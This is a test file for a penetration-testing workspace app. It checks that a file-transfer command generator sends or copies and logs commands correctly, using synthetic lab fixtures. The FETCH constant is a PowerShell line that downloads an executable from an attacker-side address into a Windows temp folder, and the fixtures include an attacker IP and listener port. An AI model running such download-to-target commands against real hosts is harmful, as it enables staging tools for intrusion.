import { QueryClientProvider } from "@tanstack/react-query";
import { act, render, screen, waitFor, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { MemoryRouter } from "react-router";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { setImported } from "../../../engines/library/store";
import { TransferGenerator } from "../../../features/generators/TransferGenerator/TransferGenerator";
import { TerminalEngagementContext } from "../../../features/terminal/sendToTerminal";
import { useTerminalPanelStore } from "../../../features/terminal/useTerminalPanelStore";
import { api } from "../../../lib/api";
import { makeQueryClient } from "../../../lib/queryClient";
import { setOs } from "../../../lib/shortcuts";
import { TooltipProvider } from "../../../ui";
import { usePageShortcutsStore } from "../../../ui/pageShortcuts";
import type { Engagement } from "../../../types/engagement";
import type { Host } from "../../../types/host";
import type { LogEntryInput } from "../../../types/log";

vi.mock("../../../lib/api");
const m = vi.mocked(api, true);

// Synthetic fixtures only (RFC 5737 addresses, invented names).
const E1: Engagement = {
  id: "e1", name: "Lab Zz", kind: "lab", client: null, subLabel: null, scopeCidrs: ["198.51.100.0/24"],
  domain: null, startsAt: null, endsAt: null, timeboxStart: null, timeboxMinutes: null, status: "active",
  createdAt: 1, updatedAt: 1, lastActivityAt: null, lastRanOn: null, msfHostId: null, timeboxPausedMs: 0, timeboxPausedAt: null, captureOn: true, clearTerminalOnLock: false,
};
const ZZ: Host = {
  id: "zz02", engagementId: "e1", name: "ZZ02", ip: "198.51.100.7", os: "windows", boardColumn: "information-gathering", boardManual: false,
  dualHomed: false, boardDerived: null, accessReviewedAt: null, adSet: null, adSetEffective: false, access: "none", createdAt: 1, updatedAt: 1,
};
const TOOLKIT = [{ os: "windows" as const, purpose: "Enumeration", file: "zzpeas.exe", note: "", where: "", staged: true }];
const FETCH = "iwr -Uri http://192.0.2.9/zz.exe -OutFile C:\\Windows\\Temp\\zz.exe -UseBasicParsing";

function mount(terminal: boolean) {
  const gen = <TransferGenerator engagementId="e1" hostId="zz02" os="windows" lhost="192.0.2.9" focusToken={() => {}} />;
  return render(
    <QueryClientProvider client={makeQueryClient()}>
      <TooltipProvider>
        <MemoryRouter>{terminal ? <TerminalEngagementContext value="e1">{gen}</TerminalEngagementContext> : gen}</MemoryRouter>
      </TooltipProvider>
    </QueryClientProvider>,
  );
}

/** Types a file, so both halves show, and returns the target half's block (the fetch). */
async function filled(user: ReturnType<typeof userEvent.setup>) {
  await user.type(await screen.findByRole("combobox", { name: "Value for FILE" }), "zz.exe");
  return await screen.findByText((_, el) => el?.tagName === "PRE" && el.textContent === FETCH);
}

beforeEach(() => {
  vi.resetAllMocks();
  setOs("mac");
  usePageShortcutsStore.setState({ surfaces: [] });
  setImported({ commands: [], cards: [], toolkit: TOOLKIT });
  m.settingsGet.mockResolvedValue({
    autoLockMinutes: 30, backupRetention: 14, machines: ["Kali (VM)"], attackerIp: "192.0.2.9", listenerPort: "4444", kaliUser: "kali",
    windowsToolsDir: "~/tools/windows", linuxToolsDir: "~/tools/linux", fieldManualPath: "~/fm", nvdKeySet: false, reportName: "", reportEmail: "", reportOsid: "", reportMethodology: "", reportIntroduction: "", reportGuidesHidden: [],
  });
  m.engagementGet.mockResolvedValue(E1);
  m.hostsList.mockResolvedValue([ZZ]);
  m.hostIdentityGet.mockResolvedValue(null);
  m.servicesListEngagement.mockResolvedValue([]);
  m.tunnelsList.mockResolvedValue([]);
  m.logList.mockResolvedValue([]);
  m.credentialsList.mockResolvedValue([]);
  m.credAttemptsList.mockResolvedValue([]);
  m.logCreate.mockImplementation(async (_e, input: LogEntryInput) => ({ ...input, id: "l1", engagementId: "e1", at: 1, createdAt: 1, updatedAt: 1 }) as never);
});
afterEach(() => {
  vi.restoreAllMocks();
  setImported({ commands: [], cards: [] });
});

describe("Transfer with a terminal panel (RAV-163)", () => {
  it("⌘↵ in a command block sends that command to the terminal, without Enter, and logs nothing", async () => {
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    mount(true);
    const fetch = await filled(user);
    const box = fetch.closest<HTMLElement>(".command-block__box")!;
    act(() => within(box).getByRole("button", { name: /^Copy command/ }).focus());
    await user.keyboard("{Meta>}{Enter}{/Meta}");
    expect(send).toHaveBeenCalledWith("e1", null, FETCH);
    expect(send.mock.calls[0]![2]).not.toMatch(/[\r\n]$/);
    expect(m.logCreate).not.toHaveBeenCalled();
    // Send's tooltip names the key, and the page lists it under Command blocks.
    await user.hover(within(box).getByRole("button", { name: /^Send to terminal/ }));
    expect(await screen.findByRole("tooltip")).toHaveTextContent("⌘↵");
    expect(usePageShortcutsStore.getState().surfaces.map((g) => g.title)).toEqual(["Command blocks"]);
  });

  it("⌘↵ outside the command blocks still copies and logs the target half", async () => {
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    mount(true);
    await filled(user);
    expect(screen.getByRole("combobox", { name: "Value for FILE" })).toHaveFocus();
    await user.keyboard("{Meta>}{Enter}{/Meta}");
    await waitFor(() => expect(m.logCreate).toHaveBeenCalled());
    expect(m.logCreate.mock.calls[0]![1]).toMatchObject({ content: { kind: "command", blocks: [{ command: FETCH }] } });
    expect(send).not.toHaveBeenCalled();
    expect(screen.getByText(/In one, it sends that command to the terminal\./)).toBeInTheDocument();
  });

  it("without a terminal panel the note is as before", async () => {
    const user = userEvent.setup();
    mount(false);
    await filled(user);
    expect(screen.queryByText(/sends that command to the terminal/)).toBeNull();
    expect(screen.queryByText(/Outside a command block/)).toBeNull();
  });
});
